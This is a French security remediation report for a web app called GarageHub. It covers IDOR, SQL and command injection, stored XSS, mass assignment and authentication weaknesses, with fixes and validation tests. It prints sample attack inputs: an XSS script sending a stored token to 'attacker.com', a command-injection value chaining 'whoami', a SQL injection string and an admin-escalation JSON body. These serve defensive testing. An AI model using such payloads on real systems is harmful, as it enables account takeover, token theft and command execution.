# GarageHub — Rapport de sécurisation

## Phase 2 — Autorisation (IDOR / BOLA)

### Failles identifiées

| Endpoint | Méthode | Problème |
|---|---|---|
| `/api/orders/:id` | GET | Tout utilisateur authentifié peut lire n'importe quelle commande en changeant l'ID |
| `/api/vehicles/:id` | GET | Tout utilisateur authentifié peut lire n'importe quel véhicule |
| `/api/users/` | GET | Tout utilisateur authentifié peut lister tous les comptes |
| `/api/users/:id` | GET | Tout utilisateur peut lire le profil complet d'un autre utilisateur |
| `/api/users/:id` | PUT | Tout utilisateur peut modifier le compte d'un autre utilisateur |

### Corrections appliquées

**`routes/orders.ts` — `GET /:id`**
- `findUnique` remplacé par `findFirst`
- Ajout de `userId: req.user.id` dans le `where` pour les non-admins
- Retourne 404 si la commande n'existe pas ou n'appartient pas à l'utilisateur

**`routes/vehicles.ts` — `GET /:id`**
- Même pattern : `findFirst` avec `ownerId: req.user.id` pour les non-admins

**`routes/users.ts` — `GET /`**
- Ajout d'une vérification `isAdmin` : retourne 403 pour tout utilisateur non-admin

**`routes/users.ts` — `GET /:id` et `PUT /:id`**
- Vérification avant la requête DB : si `!isAdmin && req.user.id !== requestedId` → 403
- Note : la faille Mass Assignment sur `PUT /:id` (champ `role`, `isAdmin`) sera corrigée en Phase 5

### Tests de validation

| Test | Résultat attendu |
|---|---|
| User A lit sa propre commande | 200 OK |
| User A lit la commande de User B | 404 |
| User A lit son propre profil | 200 OK |
| User A lit le profil de User B | 403 |
| User A liste tous les utilisateurs | 403 |
| Admin lit n'importe quelle commande | 200 OK |
| Admin liste tous les utilisateurs | 200 OK |

---

## Phase 3 — Injections

### Failles identifiées

| Endpoint | Type | Problème |
|---|---|---|
| `GET /api/search?q=` | SQL Injection | Concaténation directe de `req.query.q` dans une requête raw via `$queryRawUnsafe` |
| `POST /api/diagnostic/ping` | Command Injection (RCE) | `req.body.host` injecté directement dans une commande shell via `exec()` |
| `GET /api/orders/:id`, `GET /api/vehicles/:id`, `GET /api/users/:id`, `PUT /api/users/:id` | Validation d'entrée | `req.params.id` non validé — `NaN` passé à Prisma provoque une exception non gérée |

### Corrections appliquées

**`routes/search.ts`**
- `$queryRawUnsafe` remplacé par `$queryRaw` avec template literal
- Le paramètre `q` est transmis comme valeur liée au driver, jamais interpolé dans le texte SQL

**`routes/diagnostic.ts`**
- `exec` remplacé par `execFile` — les arguments sont passés en tableau, sans shell
- Validation du champ `host` par regex `/^[a-zA-Z0-9.\-]+$/` — rejette tout métacaractère shell
- Le champ `command` supprimé de la réponse (fuite d'information)

**`routes/orders.ts`, `routes/vehicles.ts`, `routes/users.ts`**
- Ajout d'une garde `Number.isInteger(id) && id > 0` en tête de chaque handler `:id`
- Retourne 400 immédiatement si l'ID est invalide, avant tout appel DB

### Tests de validation

| Payload | Résultat attendu |
|---|---|
| `GET /api/search?q=' OR 1=1 --` | Retourne uniquement les commandes correspondant littéralement à la chaîne |
| `POST /api/diagnostic/ping` `{ "host": "127.0.0.1 && whoami" }` | 400 — host invalide |
| `GET /api/orders/abc` | 400 — id invalide |
| `GET /api/orders/-1` | 400 — id invalide |

---

## Phase 4 — XSS

### Faille identifiée

| Composant | Problème |
|---|---|
| `frontend/src/components/CommentList.tsx` | `dangerouslySetInnerHTML` utilisé pour afficher le contenu des commentaires — tout HTML posté par un utilisateur est injecté directement dans le DOM |

### Mécanisme d'attaque
L'attaquant poste un commentaire contenant un payload comme `<script>fetch('https://attacker.com?t='+localStorage.getItem('token'))</script>`. Ce contenu est sauvegardé tel quel en base. Chaque utilisateur qui charge la page exécute le script — c'est un **XSS stocké** : le payload est permanent et affecte tous les visiteurs.

### Correction appliquée
- `dangerouslySetInnerHTML` supprimé, remplacé par `{comment.content}` dans un `<p>`
- React échappe automatiquement tous les caractères HTML dans les expressions JSX
- Les champs HTML nécessitant du rendu riche auraient nécessité `DOMPurify.sanitize()` — non applicable ici

### Protections complémentaires
- **CSP** (Content-Security-Policy) et **HttpOnly cookies** traités en Phase 6

### Test de validation

| Payload | Résultat attendu |
|---|---|
| Commenter `<script>alert(1)</script>` | Texte affiché littéralement, aucun script exécuté |
| Commenter `<img src=x onerror=alert(1)>` | Texte affiché littéralement |

---

## Phase 5 — Mass Assignment

### Failles identifiées

| Endpoint | Problème |
|---|---|
| `PUT /api/auth/me` | `req.body` passé directement à `prisma.user.update()` — un utilisateur peut écrire n'importe quel champ du modèle User |
| `PUT /api/users/:id` | Même problème, avec en plus la possibilité de cibler n'importe quel compte (corrigé en Phase 2) |

### Exemple d'attaque
```json
PUT /api/auth/me
{ "isAdmin": true, "role": "admin" }
```
Sans protection, ces champs sont écrits en base et l'utilisateur devient administrateur.

### Correction appliquée
Whitelist explicite des champs autorisés par destructuring :

- Utilisateur standard : `displayName`, `phone` uniquement
- Admin : ajoute `role`, `internalNote`
- Jamais modifiables via ces endpoints : `isAdmin`, `email`, `passwordHash`, `id`, `createdAt`

Les champs non whitelistés sont silencieusement ignorés — ils ne parviennent jamais à Prisma.

### Test de validation

| Payload | Résultat attendu |
|---|---|
| `{ "isAdmin": true }` | Champ ignoré, `isAdmin` inchangé en base |
| `{ "role": "admin" }` (non-admin) | Champ ignoré |
| `{ "displayName": "nouveau" }` | Mis à jour correctement |

---

## Phase 6 — Auth, erreurs et headers

### Failles identifiées

| Zone | Problème |
|---|---|
| Mots de passe | Stockés et comparés en **clair** — toute fuite de base expose immédiatement tous les comptes |
| Énumération utilisateur | Messages d'erreur distincts (`"Email not found"` vs `"Incorrect password"`) permettent de deviner les comptes existants |
| JWT secret | Valeur par défaut codée en dur (`"garagehub-secret"`) utilisée si `JWT_SECRET` absent |
| JWT expiry | Token valide **7 jours** — une fois volé, utilisable longuement |
| Token dans localStorage | Accessible par tout JavaScript — volable via XSS |
| Brute force login | Aucune limitation du nombre de tentatives |
| CORS | `origin: true` — tout domaine peut faire des requêtes authentifiées |
| Headers HTTP | Aucun header de sécurité (`X-Frame-Options`, `CSP`, etc.) |
| Debug route | `GET /api/debug/error` unauthentifiée — expose stack trace, `cwd`, version Node |
| Config route | `GET /api/config/public` expose `debug: true`, `tokenStorage: "localStorage"`, `databaseProvider: "sqlite"` |
| Erreurs non gérées | Exceptions non catchées remontent en 500 avec détails internes |

### Corrections appliquées

**`lib/auth.ts` — Mots de passe**
- Ajout de `hashPassword()` (Node `crypto.scryptSync` + sel aléatoire 16 octets)
- Ajout de `verifyPassword()` avec `crypto.timingSafeEqual` (résistant aux timing attacks)
- `seed.ts` mis à jour pour stocker les mots de passe hachés

**`routes/auth.ts` — Login**
- `user.passwordHash !== password` → `verifyPassword(password, user.passwordHash)`
- Messages d'erreur fusionnés en `"Invalid credentials"` (anti-énumération)
- Rate limiter in-memory : 10 tentatives par IP par 15 minutes → 429
- Token retourné via `Set-Cookie: token=...; HttpOnly; SameSite=Strict` au lieu du body JSON
- Logout appelle `res.clearCookie()`

**`lib/auth.ts` — JWT**
- Expiry `"7d"` → `"1h"`
- Avertissement console si `JWT_SECRET` non défini en environnement

**`middleware/auth.ts` — Lecture du token**
- Lit le token depuis le cookie HttpOnly (parsing manuel de `req.headers.cookie`)
- Fallback sur `Authorization: Bearer` pour les clients API (Postman, etc.)
- `detail: String(error)` supprimé de la réponse d'erreur

**`app.ts` — CORS et headers**
- `origin: true` → `process.env.FRONTEND_URL || "http://localhost:3000"`
- Headers de sécurité ajoutés manuellement : `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Content-Security-Policy: default-src 'self'`
- Middleware d'erreur global ajouté — retourne `"An internal error occurred"` sans détails

**`routes/debug.ts`**
- Route protégée par `requireAuth` + vérification `isAdmin`
- Stack trace, `cwd` et version Node supprimés de la réponse

**`routes/config.ts`**
- Réponse réduite à `{ appName, version }` — suppression de `debug`, `tokenStorage`, `databaseProvider`, `environment`, `apiBaseUrl`

**Frontend — `lib/auth.ts`, `lib/api.ts`, `LoginForm.tsx`**
- Token retiré de `localStorage` — `saveSession()` ne prend plus que l'objet user
- `api.ts` : suppression du header `Authorization`, ajout de `credentials: "include"` (le cookie est envoyé automatiquement)
- `LoginForm.tsx` : adapté à la nouvelle réponse `{ user }` (plus de `token`)

### Tests de validation

| Test | Résultat attendu |
|---|---|
| Login avec bon mot de passe | 200, cookie HttpOnly positionné |
| Login avec mauvais mot de passe | 401 `"Invalid credentials"` |
| Login avec email inexistant | 401 `"Invalid credentials"` (même message) |
| 11 tentatives login depuis même IP | 429 après la 10e |
| `GET /api/debug/error` sans token | 401 |
| `GET /api/debug/error` en tant qu'admin | 500 sans stack trace |
| `GET /api/config/public` | Retourne uniquement `appName` et `version` |
| Requête depuis origine non autorisée | CORS bloqué |
| `localStorage.getItem("garagehub_token")` après login | `null` |
